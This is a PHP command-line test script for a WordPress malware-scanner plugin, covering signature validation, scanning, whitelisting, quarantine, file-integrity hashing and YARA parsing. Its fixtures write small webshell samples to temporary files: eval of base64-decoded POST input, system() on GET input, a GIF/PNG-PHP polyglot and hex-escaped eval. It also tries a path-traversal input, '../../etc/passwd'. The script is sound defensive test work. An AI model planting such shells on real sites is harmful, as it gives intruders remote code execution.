<?php declare(strict_types=1);

if (!defined('ABSPATH') && PHP_SAPI !== 'cli') {
    exit;
}

PHP_SAPI === 'cli' || exit(1);

$tmp_root    = sys_get_temp_dir() . '/juslintek_sec_eng_' . bin2hex(random_bytes(4));
$tmp_web     = $tmp_root . '/web';
$tmp_wp      = $tmp_web . '/wp';
$tmp_uploads = $tmp_web . '/app/uploads';
$tmp_storage = $tmp_uploads . '/juslintek-security';

@mkdir($tmp_wp . '/wp-includes', 0755, true); // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged,WordPress.WP.AlternativeFunctions.file_system_operations_mkdir -- Standalone CLI test fixture/stub.
@mkdir($tmp_uploads, 0755, true); // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged,WordPress.WP.AlternativeFunctions.file_system_operations_mkdir -- Standalone CLI test fixture/stub.
@mkdir($tmp_web . '/app/plugins/demo-plugin', 0755, true); // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged,WordPress.WP.AlternativeFunctions.file_system_operations_mkdir -- Standalone CLI test fixture/stub.
@mkdir($tmp_storage, 0755, true); // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged,WordPress.WP.AlternativeFunctions.file_system_operations_mkdir -- Standalone CLI test fixture/stub.

define('ABSPATH', $tmp_wp . '/');
define('WP_CONTENT_DIR', $tmp_web . '/app');

if (!function_exists('wp_upload_dir')) {
    function wp_upload_dir(): array {
        return ['basedir' => WP_CONTENT_DIR . '/uploads'];
    }
}
if (!function_exists('wp_mkdir_p')) {
    function wp_mkdir_p(string $target): bool {
        return is_dir($target) || @mkdir($target, 0755, true); // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged,WordPress.WP.AlternativeFunctions.file_system_operations_mkdir -- Standalone CLI test fixture/stub.
    }
}
if (!function_exists('get_option')) {
    function get_option(string $option, mixed $default_value = false): mixed {
        return $GLOBALS['juslintek_test_options'][$option] ?? $default_value;
    }
}
if (!function_exists('update_option')) {
    function update_option(string $option, mixed $value): bool {
        $GLOBALS['juslintek_test_options'][$option] = $value;
        return true;
    }
}
if (!function_exists('__')) {
    function __(string $text, string $domain = 'default'): string { // phpcs:ignore Generic.CodeAnalysis.UnusedFunctionParameter.FoundAfterLastUsed -- Standalone CLI test fixture/stub.
        return $text;
    }
}

$GLOBALS['juslintek_test_options'] = [
    'juslintek_security_settings' => [
        'waf_enabled'       => 1,
        'waf_mode'          => 'block',
        'block_xmlrpc'      => 1,
        'headers_enabled'   => 1,
        'login_protection'  => 1,
        'integrity_enabled' => 1,
        'twofa_enabled'     => 0,
    ],
];

require_once dirname(__DIR__) . '/autoload.php';

use Juslintek\Security\ConfigAuditor;
use Juslintek\Security\FileIntegrity;
use Juslintek\Security\MalwareScanner;
use Juslintek\Security\ScannerDaemon;
use Juslintek\Security\SecurityAudit;
use Juslintek\Security\SignatureFeed;
use Juslintek\Security\ThreatIntel;
use Juslintek\Security\VulnerabilityScanner;

function rm_rf(string $dir): void {
    if (!is_dir($dir)) {
        return;
    }
    $items = scandir($dir);
    if (!is_array($items)) {
        return;
    }
    foreach ($items as $item) {
        if ('.' === $item || '..' === $item) {
            continue;
        }
        $path = $dir . '/' . $item;
        if (is_dir($path) && !is_link($path)) {
            rm_rf($path);
        } else {
            @unlink($path); // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged,WordPress.WP.AlternativeFunctions.unlink_unlink -- Standalone CLI test fixture/stub.
        }
    }
    @rmdir($dir); // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged,WordPress.WP.AlternativeFunctions.file_system_operations_rmdir -- Standalone CLI test fixture/stub.
}

try {
    // 1. SignatureFeed::builtin_bundle()
    $bundle = SignatureFeed::builtin_bundle();
    assert(!empty($bundle['version']));
    assert(count($bundle['malware_rules']) >= 35);
    assert(count($bundle['request_rules']) >= 25);
    assert(!empty($bundle['bad_hashes']));

    foreach ($bundle['malware_rules'] as $rule) {
        assert(!empty($rule['id']));
        assert(!empty($rule['category']));
        assert(in_array($rule['severity'], ['critical', 'high', 'medium'], true));
        assert(!empty($rule['extensions']) && is_array($rule['extensions']));
        assert(false !== @preg_match($rule['pattern'], '')); // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged -- Standalone CLI test fixture/stub.
        assert(SignatureFeed::is_safe_regex($rule['pattern']) === true);
    }

    foreach ($bundle['request_rules'] as $rule) {
        assert(!empty($rule['id']));
        assert(!empty($rule['category']));
        assert(in_array($rule['severity'], ['critical', 'high', 'medium', 'low'], true));
        assert(in_array($rule['target'], ['uri', 'query', 'body', 'input', 'ua', 'all'], true));
        assert(false !== @preg_match($rule['pattern'], '')); // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged -- Standalone CLI test fixture/stub.
        assert(SignatureFeed::is_safe_regex($rule['pattern']) === true);
    }

    // 2. SignatureFeed::validate_remote_bundle()
    $valid_hash   = str_repeat('a', 64);
    $mixed_bundle = SignatureFeed::validate_remote_bundle([
        'version'       => '2026.11.24',
        'malware_rules' => [
            [
                'id'         => 'custom_ok',
                'category'   => 'backdoor',
                'severity'   => 'high',
                'label'      => 'Custom test rule',
                'pattern'    => '/evil_custom_fn\s*\(/i',
                'extensions' => ['php'],
            ],
            [
                'id'         => 'custom_broken_regex',
                'category'   => 'backdoor',
                'severity'   => 'high',
                'label'      => 'Broken regex',
                'pattern'    => '/[unclosed',
                'extensions' => ['php'],
            ],
            [
                'id'         => 'custom_redos',
                'category'   => 'backdoor',
                'severity'   => 'high',
                'label'      => 'Nested quantifier ReDoS',
                'pattern'    => '/(a+)+$/',
                'extensions' => ['php'],
            ],
        ],
        'bad_hashes'    => [
            $valid_hash => 'Known dropper',
            'not-a-sha' => 'Invalid hash',
        ],
        'blocked_ips'   => [
            '203.0.113.5',
            '198.51.100.0/24',
            '2001:db8::/32',
            '999.999.999.999',
            '10.0.0.1/99',
        ],
    ]);

    assert($mixed_bundle['valid'] === true);
    assert(count($mixed_bundle['bundle']['malware_rules']) === 1);
    assert($mixed_bundle['bundle']['malware_rules'][0]['id'] === 'custom_ok');
    assert(count($mixed_bundle['bundle']['bad_hashes']) === 1);
    assert(isset($mixed_bundle['bundle']['bad_hashes'][$valid_hash]));
    assert(count($mixed_bundle['bundle']['blocked_ips']) === 3);
    assert($mixed_bundle['rejected'] === 5);
    assert(count($mixed_bundle['errors']) === 5);

    $bad_only = SignatureFeed::validate_remote_bundle([
        'malware_rules' => [
            ['id' => 'broken', 'label' => 'Broken', 'severity' => 'high', 'pattern' => '/(unclosed'],
        ],
    ]);
    assert($bad_only['valid'] === false);
    assert($bad_only['rejected'] === 1);

    // 3. SignatureFeed::update() & get_status()
    $update_res = SignatureFeed::update(['sync_wp_checksums' => false], $tmp_storage);
    assert(file_exists($tmp_storage . '/' . SignatureFeed::SIGNATURES_FILE));
    assert(!empty($update_res['last_updated']));
    assert($update_res['counts']['malware_rules'] >= 35);
    assert($update_res['counts']['request_rules'] >= 25);

    $feed_status = SignatureFeed::get_status($tmp_storage);
    assert($feed_status['last_updated'] === $update_res['last_updated']);
    assert($feed_status['counts']['malware_rules'] === $update_res['counts']['malware_rules']);

    // 4. MalwareScanner::scan()
    $benign_file = $tmp_web . '/app/plugins/demo-plugin/clean.php';
    file_put_contents($benign_file, "<?php\nfunction demo_hello(): string { return 'hello'; }\n"); // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.

    $webshell_file = $tmp_web . '/app/plugins/demo-plugin/webshell.php';
    $webshell_body = "<?php\n// hidden\n@eval(base64_decode(\$_POST['x']));\n";
    file_put_contents($webshell_file, $webshell_body); // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.

    $gif_shell_file = $tmp_web . '/app/plugins/demo-plugin/logo.php';
    file_put_contents($gif_shell_file, "GIF89a<?php system(\$_GET['c']); ?>\n"); // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.

    $uploads_evil = $tmp_uploads . '/evil.php';
    file_put_contents($uploads_evil, "<?php echo 'rogue';\n"); // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.

    // EICAR test string matches built-in bad SHA-256 hash in a scanned .js file.
    $eicar_file = $tmp_web . '/app/plugins/demo-plugin/eicar.js';
    file_put_contents($eicar_file, 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'); // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.

    // Verified manifest file (clean when deep=false, also has a pattern to verify deep=true scans it).
    $manifest_file = $tmp_web . '/app/plugins/demo-plugin/manifest-verified.php';
    file_put_contents($manifest_file, "<?php\n@eval(str_rot13('nop'));\n"); // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    $manifest_content = hash_file('sha256', $manifest_file) . "  web/app/plugins/demo-plugin/manifest-verified.php\n";
    file_put_contents($tmp_root . '/SOURCE-MANIFEST.sha256', $manifest_content); // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.

    // Self-exclusion check against the juslintek-security plugin directory itself.
    $self_scan = MalwareScanner::scan(dirname(__DIR__), [
        'storage_dir' => $tmp_storage,
        'save_report' => false,
    ]);
    assert($self_scan['scanned'] === 0);
    assert(empty($self_scan['suspicious']));

    // Fast mode scan (skips manifest-verified file).
    $fast_scan = MalwareScanner::scan($tmp_web, [
        'project_root' => $tmp_root,
        'storage_dir'  => $tmp_storage,
        'deep'         => false,
    ]);
    assert($fast_scan['skipped_verified'] === 1);
    assert($fast_scan['scanned'] === 5);

    $flagged_files = array_column($fast_scan['suspicious'], 'file');
    assert(!in_array('web/app/plugins/demo-plugin/clean.php', $flagged_files, true));
    assert(!in_array('web/app/plugins/demo-plugin/manifest-verified.php', $flagged_files, true));
    assert(in_array('web/app/plugins/demo-plugin/webshell.php', $flagged_files, true));
    assert(in_array('web/app/plugins/demo-plugin/logo.php', $flagged_files, true));
    assert(in_array('web/app/uploads/evil.php', $flagged_files, true));
    assert(in_array('web/app/plugins/demo-plugin/eicar.js', $flagged_files, true));

    // Verify executable_in_uploads rule and line/snippet metadata.
    $by_file = [];
    foreach ($fast_scan['findings'] as $f) {
        $by_file[$f['file']] = $f;
    }
    assert($by_file['web/app/uploads/evil.php']['rule_id'] === 'executable_in_uploads');
    assert($by_file['web/app/uploads/evil.php']['severity'] === 'critical');
    assert($by_file['web/app/plugins/demo-plugin/webshell.php']['line'] === 3);
    assert(str_contains($by_file['web/app/plugins/demo-plugin/webshell.php']['snippet'], 'eval'));
    assert($by_file['web/app/plugins/demo-plugin/eicar.js']['rule_id'] === 'known_bad_hash');

    // Deep mode scan (does NOT skip manifest-verified file).
    $deep_scan = MalwareScanner::scan($tmp_web, [
        'project_root' => $tmp_root,
        'storage_dir'  => $tmp_storage,
        'deep'         => true,
    ]);
    $deep_files = array_column($deep_scan['suspicious'], 'file');
    assert(in_array('web/app/plugins/demo-plugin/manifest-verified.php', $deep_files, true));

    // Whitelist test: whitelisting suppresses matching SHA-256, tampering invalidates it.
    $wl_res = MalwareScanner::whitelist_file('web/app/plugins/demo-plugin/webshell.php', $tmp_root, $tmp_storage);
    assert($wl_res['success'] === true);
    assert(array_key_exists('web/app/plugins/demo-plugin/webshell.php', MalwareScanner::get_whitelist($tmp_storage)));

    $after_wl = MalwareScanner::scan($tmp_web, [
        'project_root' => $tmp_root,
        'storage_dir'  => $tmp_storage,
    ]);
    $after_wl_files = array_column($after_wl['suspicious'], 'file');
    assert(!in_array('web/app/plugins/demo-plugin/webshell.php', $after_wl_files, true));

    // Tamper with whitelisted file -> must be flagged again.
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents($webshell_file, $webshell_body . "// tampered\n");
    $after_tamper = MalwareScanner::scan($tmp_web, [
        'project_root' => $tmp_root,
        'storage_dir'  => $tmp_storage,
    ]);
    $after_tamper_files = array_column($after_tamper['suspicious'], 'file');
    assert(in_array('web/app/plugins/demo-plugin/webshell.php', $after_tamper_files, true));
    assert(MalwareScanner::remove_whitelist('web/app/plugins/demo-plugin/webshell.php', $tmp_storage) === true);

    // Path traversal rejection in quarantine_file()
    $trav1 = MalwareScanner::quarantine_file('../../etc/passwd', $tmp_root, $tmp_storage);
    assert($trav1['success'] === false);
    $trav2 = MalwareScanner::quarantine_file('/etc/passwd', $tmp_root, $tmp_storage);
    assert($trav2['success'] === false);

    // Quarantine -> list -> restore -> verify bytes -> quarantine -> delete
    $orig_bytes = (string) file_get_contents($uploads_evil); // phpcs:ignore WordPress.WP.AlternativeFunctions.file_get_contents_file_get_contents -- Standalone CLI test fixture/stub.
    $q_res      = MalwareScanner::quarantine_file('web/app/uploads/evil.php', $tmp_root, $tmp_storage, 'executable_in_uploads');
    assert($q_res['success'] === true);
    assert(!file_exists($uploads_evil));

    $q_list = MalwareScanner::list_quarantine($tmp_storage);
    assert(count($q_list) === 1);
    $q_id = $q_list[0]['id'];
    assert($q_list[0]['original_rel_path'] === 'web/app/uploads/evil.php');
    assert(file_exists($tmp_storage . '/' . MalwareScanner::QUARANTINE_DIR . '/' . $q_id . '.quarantine'));

    $restored = MalwareScanner::restore_quarantine($q_id, $tmp_storage);
    assert($restored['success'] === true);
    assert(file_exists($uploads_evil));
    assert(file_get_contents($uploads_evil) === $orig_bytes); // phpcs:ignore WordPress.WP.AlternativeFunctions.file_get_contents_file_get_contents -- Standalone CLI test fixture/stub.
    assert(count(MalwareScanner::list_quarantine($tmp_storage)) === 0);

    $q_res2 = MalwareScanner::quarantine_file('web/app/uploads/evil.php', $tmp_root, $tmp_storage, 'executable_in_uploads');
    assert($q_res2['success'] === true);
    $q_id2 = $q_res2['item']['id'];
    $del   = MalwareScanner::delete_quarantine($q_id2, $tmp_storage);
    assert($del['success'] === true);
    assert(!file_exists($tmp_storage . '/' . MalwareScanner::QUARANTINE_DIR . '/' . $q_id2 . '.quarantine'));
    assert(count(MalwareScanner::list_quarantine($tmp_storage)) === 0);

    // 5. SecurityAudit::run()
    $audit = SecurityAudit::run($tmp_root, $tmp_storage);
    assert(is_int($audit['score']));
    assert($audit['score'] >= 0 && $audit['score'] <= 100);
    assert(in_array($audit['grade'], ['A', 'B', 'C', 'D', 'F'], true));
    assert($audit['counts']['total'] === 14);
    assert(count($audit['checks']) === 14);
    foreach ($audit['checks'] as $chk) {
        assert(!empty($chk['id']) && !empty($chk['label']));
        assert(in_array($chk['status'], ['pass', 'warn', 'fail'], true));
        assert(is_int($chk['weight']) && $chk['weight'] > 0);
        assert(is_bool($chk['can_auto_fix']));
        assert(array_key_exists('fix_hint', $chk));
    }

    // 6. Smart MalwareScanner, FileIntegrity Index, Pure-PHP YARA Rules, and VulnerabilityScanner
    $smart_root    = $tmp_root . '/smart';
    $smart_scan    = $smart_root . '/scan';
    $smart_storage = $smart_root . '/storage';
    wp_mkdir_p($smart_scan . '/web/wp/wp-includes');
    wp_mkdir_p($smart_scan . '/web/app/plugins/cookie-notice/includes');
    wp_mkdir_p($smart_scan . '/web/app/plugins/custom-vendor');
    wp_mkdir_p($smart_scan . '/web/app/uploads');
    wp_mkdir_p($smart_storage);

    // 6A. Priority Hash Verification & Breakdown (wp_core, wporg_plugin, manifest, custom_hash, and uploads/ non-skip)
    $smart_core_file   = $smart_scan . '/web/wp/wp-includes/version.php';
    $smart_wporg_file  = $smart_scan . '/web/app/plugins/cookie-notice/includes/welcome-api.php';
    $smart_custom_file = $smart_scan . '/web/app/plugins/custom-vendor/lib.php';
    $smart_upload_file = $smart_scan . '/web/app/uploads/should-not-skip.php';

    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents($smart_core_file, "<?php\n\$wp_version = '6.7.1';\n");
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents($smart_wporg_file, "<?php\nfunction cn_welcome_ping(): string { return 'ok'; }\n");
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents($smart_custom_file, "<?php\nfunction custom_vendor_helper(): int { return 42; }\n");
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents($smart_upload_file, "<?php\necho 'rogue-upload';\n");

    $core_md5      = (string) md5_file($smart_core_file);
    $wporg_sha256  = (string) hash_file('sha256', $smart_wporg_file);
    $custom_sha256 = (string) hash_file('sha256', $smart_custom_file);
    $upload_sha256 = (string) hash_file('sha256', $smart_upload_file);

    $custom_index = [
        'files'   => [
            'web/wp/wp-includes/version.php'                           => [
                'source' => 'wp_core',
                'sha256' => null,
                'md5'    => $core_md5,
            ],
            'web/app/plugins/cookie-notice/includes/welcome-api.php'   => [
                'source' => 'wporg_plugin',
                'sha256' => $wporg_sha256,
                'md5'    => null,
            ],
            'web/app/plugins/custom-vendor/lib.php'                    => [
                'source' => 'custom_hash',
                'sha256' => $custom_sha256,
                'md5'    => null,
            ],
            'web/app/uploads/should-not-skip.php'                      => [
                'source' => 'custom_hash',
                'sha256' => $upload_sha256,
                'md5'    => null,
            ],
        ],
        'sources' => [
            'manifest'     => 0,
            'wp_core'      => 1,
            'wporg_plugin' => 1,
            'custom_hash'  => 2,
        ],
    ];

    $smart_res = MalwareScanner::scan($smart_scan, [
        'project_root'    => $smart_scan,
        'storage_dir'     => $smart_storage,
        'hash_index'      => $custom_index,
        'fetch_checksums' => false,
        'deep'            => false,
        'save_report'     => false,
    ]);

    assert($smart_res['skipped_verified'] === 3);
    assert($smart_res['verified_breakdown']['wp_core'] === 1);
    assert($smart_res['verified_breakdown']['wporg_plugin'] === 1);
    assert($smart_res['verified_breakdown']['custom_hash'] === 1);
    assert($smart_res['scanned'] === 1);
    assert(count($smart_res['findings']) === 1);
    assert($smart_res['findings'][0]['file'] === 'web/app/uploads/should-not-skip.php');
    assert($smart_res['findings'][0]['rule_id'] === 'executable_in_uploads');

    // Direct FileIntegrity::is_file_verified_by_index() checks (wp_core md5, wporg_plugin sha256, custom_hash, manifest, and tampered rejection)
    assert(FileIntegrity::is_file_verified_by_index($smart_core_file, 'web/wp/wp-includes/version.php', $custom_index) === 'wp_core');
    assert(FileIntegrity::is_file_verified_by_index($smart_wporg_file, 'web/app/plugins/cookie-notice/includes/welcome-api.php', $custom_index, $wporg_sha256) === 'wporg_plugin');
    assert(FileIntegrity::is_file_verified_by_index($smart_custom_file, 'web/app/plugins/custom-vendor/lib.php', $custom_index, $custom_sha256) === 'custom_hash');
    assert(FileIntegrity::is_file_verified_by_index($smart_custom_file, 'web/app/plugins/custom-vendor/lib.php', $custom_index, str_repeat('0', 64)) === null);

    // Manifest priority over custom_hash via FileIntegrity::build_verified_hash_index()
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents(
        $smart_storage . '/' . FileIntegrity::CUSTOM_HASHES_FILE,
        FileIntegrity::simd_encode([
            'hashes' => [
                'web/app/plugins/cookie-notice/includes/welcome-api.php' => $wporg_sha256,
                'web/app/plugins/custom-vendor/lib.php'                  => $custom_sha256,
            ],
        ])
    );
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents(
        $smart_scan . '/SOURCE-MANIFEST.sha256',
        $wporg_sha256 . "  web/app/plugins/cookie-notice/includes/welcome-api.php\n"
    );
    $built_index = FileIntegrity::build_verified_hash_index($smart_scan, $smart_storage, ['fetch_missing' => false]);
    assert(FileIntegrity::is_file_verified_by_index($smart_wporg_file, 'web/app/plugins/cookie-notice/includes/welcome-api.php', $built_index, $wporg_sha256) === 'manifest');
    assert(FileIntegrity::is_file_verified_by_index($smart_custom_file, 'web/app/plugins/custom-vendor/lib.php', $built_index, $custom_sha256) === 'custom_hash');

    // Modified file must be rejected (null) for both MD5 and SHA-256
    $tampered_core_tmp = $smart_root . '/tampered-version.php';
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents($tampered_core_tmp, "<?php\n\$wp_version = '6.7.1-tampered';\n");
    assert(FileIntegrity::is_file_verified_by_index($tampered_core_tmp, 'web/wp/wp-includes/version.php', $custom_index) === null);
    assert(FileIntegrity::is_file_verified_by_index($tampered_core_tmp, 'web/app/plugins/custom-vendor/lib.php', $custom_index) === null);

    // Negative and positive cache in FileIntegrity::get_wporg_plugin_checksums()
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents(
        $smart_storage . '/' . FileIntegrity::PLUGIN_MISS_PREFIX . 'nonexistent-plugin-1.0.0.json',
        FileIntegrity::simd_encode(['checked_at' => gmdate('c')])
    );
    assert(FileIntegrity::get_wporg_plugin_checksums('nonexistent-plugin', '1.0.0', $smart_storage, true) === []);

    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents(
        $smart_storage . '/' . FileIntegrity::PLUGIN_CACHE_PREFIX . 'cookie-notice-2.5.0.json',
        FileIntegrity::simd_encode([
            'files' => [
                'includes/welcome-api.php' => [
                    'sha256' => $wporg_sha256,
                ],
            ],
        ])
    );
    $cached_cn = FileIntegrity::get_wporg_plugin_checksums('cookie-notice', '2.5.0', $smart_storage, false);
    assert(isset($cached_cn['includes/welcome-api.php']['sha256']));
    assert($cached_cn['includes/welcome-api.php']['sha256'] === $wporg_sha256);

    // 6B. False-Positive Suppression on All 4 Reported Real-World Patterns
    $smart_fp = $smart_root . '/fp';
    $fp_files = [
        'acf-pro/includes/forms/form-front.php' =>
            "<?php\n/**\n * Example docblock with `foo` and \$_GET['x'] reference.\n */\n"
            . "function acf_test_query( \$wpdb ) {\n"
            . '    $sql = "SELECT `post_id` FROM `wp_postmeta` WHERE `meta_value` = \'" . $_POST[\'acf\'] . "\'";' . "\n"
            . "    return \$sql;\n}\n",
        'post-expirator/ActionScheduler_Abstract_ListTable.php' =>
            "<?php\nclass ActionScheduler_ListTable_Demo {\n"
            . "    public function dispatch(): void {\n"
            . "        \$callback = [\$this, 'render_col'];\n"
            . "        if (is_callable(\$callback)) {\n"
            . "            \$callback();\n"
            . "        }\n"
            . "    }\n"
            . "    public function handle(\$sanitize) {\n"
            . "        return \$sanitize(\$_GET['status']);\n"
            . "    }\n}\n",
        'phpseclib/SymmetricKey.php' =>
            '<?php $asn1_oid = "\x30\x82\x01\x22\x30\x0d\x06\x09\x2a\x86\x48\x86\xf7\x0d\x01\x01\x01\x05\x00";' . "\n",
        'symfony/Normalizer.php' =>
            '<?php $utf8_map = "\xc3\xa0\xc3\xa1\xc3\xa2\xc3\xa3\xc3\xa4\xc3\xa5\xc3\xa6\xc3\xa7\xc3\xa8\xc3\xa9\xc3\xaa\xc3\xab";' . "\n",
        'wp-2fa/class-web-authn.php' =>
            '<?php $cose_prefix = "\x30\x82\x01\x22\x30\x0d\x06\x09\x2a\x86\x48\x86\xf7\x0d\x01\x01\x01\x05\x00";' . "\n",
        'wpforms/xlsxwriter.class.php' =>
            '<?php $zip_bytes = "\xc3\xa0\xc3\xa1\xc3\xa2\xc3\xa3\xc3\xa4\xc3\xa5\xc3\xa6\xc3\xa7\xc3\xa8\xc3\xa9\xc3\xaa\xc3\xab";' . "\n",
        'tinymce/plugins/spellchecker/plugin.min.js' =>
            'var re = /[\x00-\x1f\x7f\x80-\x9f\xa0\xad\u0600]/g;' . "\n"
            . 'var chars = "\x01\x02\x03\x04\x05\x06\x07\x08\x0b\x0c\x0e\x0f";' . "\n",
    ];

    foreach ($fp_files as $fp_rel => $fp_body) {
        $fp_abs = $smart_fp . '/' . $fp_rel;
        wp_mkdir_p(dirname($fp_abs));
        // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
        file_put_contents($fp_abs, $fp_body . "\n");
    }

    $fp_scan = MalwareScanner::scan($smart_fp, [
        'project_root'    => $smart_fp,
        'storage_dir'     => $smart_storage,
        'deep'            => false,
        'fetch_checksums' => false,
        'save_report'     => false,
    ]);
    assert($fp_scan['scanned'] === count($fp_files));
    assert(count($fp_scan['findings']) === 0);

    // 6C. True-Positive Detection (Must Catch Real Threats & Byte Sequences)
    $smart_tp = $smart_root . '/tp';
    wp_mkdir_p($smart_tp);

    $tp_cases = [
        'real-backtick.php' => [
            'body'     => '<?php $out = `id {$_GET[\'c\']}`;',
            'rule_id'  => 'mw_backtick_superglobal',
            'severity' => ['critical'],
        ],
        'real-varfunc.php' => [
            'body'     => '<?php $fn = $_POST[\'f\']; $fn($_POST[\'arg\']);',
            'rule_id'  => 'mw_var_func_superglobal',
            'severity' => ['critical'],
        ],
        'real-varvar.php' => [
            'body'     => '<?php $name = \'x\'; $$name($_GET[\'cmd\']);',
            'rule_id'  => 'mw_var_func_superglobal',
            'severity' => ['critical'],
        ],
        'real-hex-php.php' => [
            'body'     => '<?php $x = "\x65\x76\x61\x6c\x28\x24\x5f\x50\x4f\x53\x54\x5b\x31\x5d\x29\x3b"; eval($x);',
            'rule_id'  => 'mw_hex_escape_burst',
            'severity' => ['high', 'critical'],
        ],
        'real-hex-js.js' => [
            'body'     => 'eval("\x61\x6c\x65\x72\x74\x28\x64\x6f\x63\x75\x6d\x65\x6e\x74\x2e\x63\x6f\x6f\x6b\x69\x65\x29");',
            'rule_id'  => 'mw_hex_escape_burst',
            'severity' => ['high', 'critical'],
        ],
        'elf-masquerade.php' => [
            'body'     => "\x7fELF\x02\x01\x01\x00",
            'rule_id'  => 'mw_binary_elf_masquerade',
            'severity' => ['critical'],
        ],
        'pe-masquerade.php' => [
            'body'     => 'MZ' . str_repeat("\x00", 58) . pack('V', 64) . "PE\x00\x00\x4c\x01",
            'rule_id'  => 'mw_binary_pe_masquerade',
            'severity' => ['critical'],
        ],
        'macho-masquerade.sh' => [
            'body'     => "\xcf\xfa\xed\xfe\x0c\x00\x00\x01",
            'rule_id'  => 'mw_binary_macho_masquerade',
            'severity' => ['critical'],
        ],
        'png-polyglot.php' => [
            'body'     => "\x89PNG\r\n\x1a\n<?php eval(\$_POST['x']); ?>",
            'rule_id'  => 'mw_image_php_polyglot',
            'severity' => ['critical'],
        ],
    ];

    foreach ($tp_cases as $tp_rel => $tp_case) {
        // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
        file_put_contents($smart_tp . '/' . $tp_rel, $tp_case['body']);
    }

    $tp_scan = MalwareScanner::scan($smart_tp, [
        'project_root'    => $smart_tp,
        'storage_dir'     => $smart_storage,
        'deep'            => false,
        'fetch_checksums' => false,
        'save_report'     => false,
    ]);
    assert($tp_scan['scanned'] === count($tp_cases));

    $tp_by_file = [];
    foreach ($tp_scan['findings'] as $tf) {
        $tp_by_file[$tf['file']] = $tf;
    }
    foreach ($tp_cases as $tp_rel => $tp_case) {
        assert(isset($tp_by_file[$tp_rel]), "Expected true positive finding for {$tp_rel}");
        assert($tp_by_file[$tp_rel]['rule_id'] === $tp_case['rule_id'], "Unexpected rule_id for {$tp_rel}");
        assert(in_array($tp_by_file[$tp_rel]['severity'], $tp_case['severity'], true), "Unexpected severity for {$tp_rel}");
    }

    // 6D. Pure-PHP YARA Rule Parsing & Scanning
    $yara_dir  = $smart_root . '/yara_test';
    $yara_evil = $yara_dir . '/wso.php';
    $yara_ok   = $yara_dir . '/safe.php';
    wp_mkdir_p($yara_dir);
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents($yara_evil, "<?php\n// FilesMan webshell sample\n\$ver = 'WSO_VERSION';\n");
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents($yara_ok, "<?php\nfunction clean_greeting(): string { return 'hello'; }\n");

    $custom_yar = $smart_root . '/custom-test.yar';
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents($custom_yar, "rule custom_marker {\n    meta:\n        severity = \"high\"\n        category = \"backdoor\"\n        description = \"Custom YARA fixture\"\n    strings:\n        \$m = \"custom_yara_marker_xyz\"\n    condition:\n        \$m\n}\n");
    $yara_custom_hit = $yara_dir . '/custom-hit.php';
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents($yara_custom_hit, "<?php // custom_yara_marker_xyz\n");

    $parsed_custom = MalwareScanner::parse_yar_rules_text((string) file_get_contents($custom_yar)); // phpcs:ignore WordPress.WP.AlternativeFunctions.file_get_contents_file_get_contents -- Standalone CLI test fixture/stub.
    assert(count($parsed_custom) === 1);
    assert($parsed_custom[0]['id'] === 'custom_marker');

    $yara_res = MalwareScanner::scan_pure_php_yara_rules(
        [$yara_evil, $yara_ok, $yara_custom_hit],
        $yara_dir,
        [$custom_yar]
    );
    assert($yara_res['used'] === true);
    assert($yara_res['rules_count'] >= 3);
    $yara_files = array_column($yara_res['findings'], 'file');
    assert(in_array('wso.php', $yara_files, true));
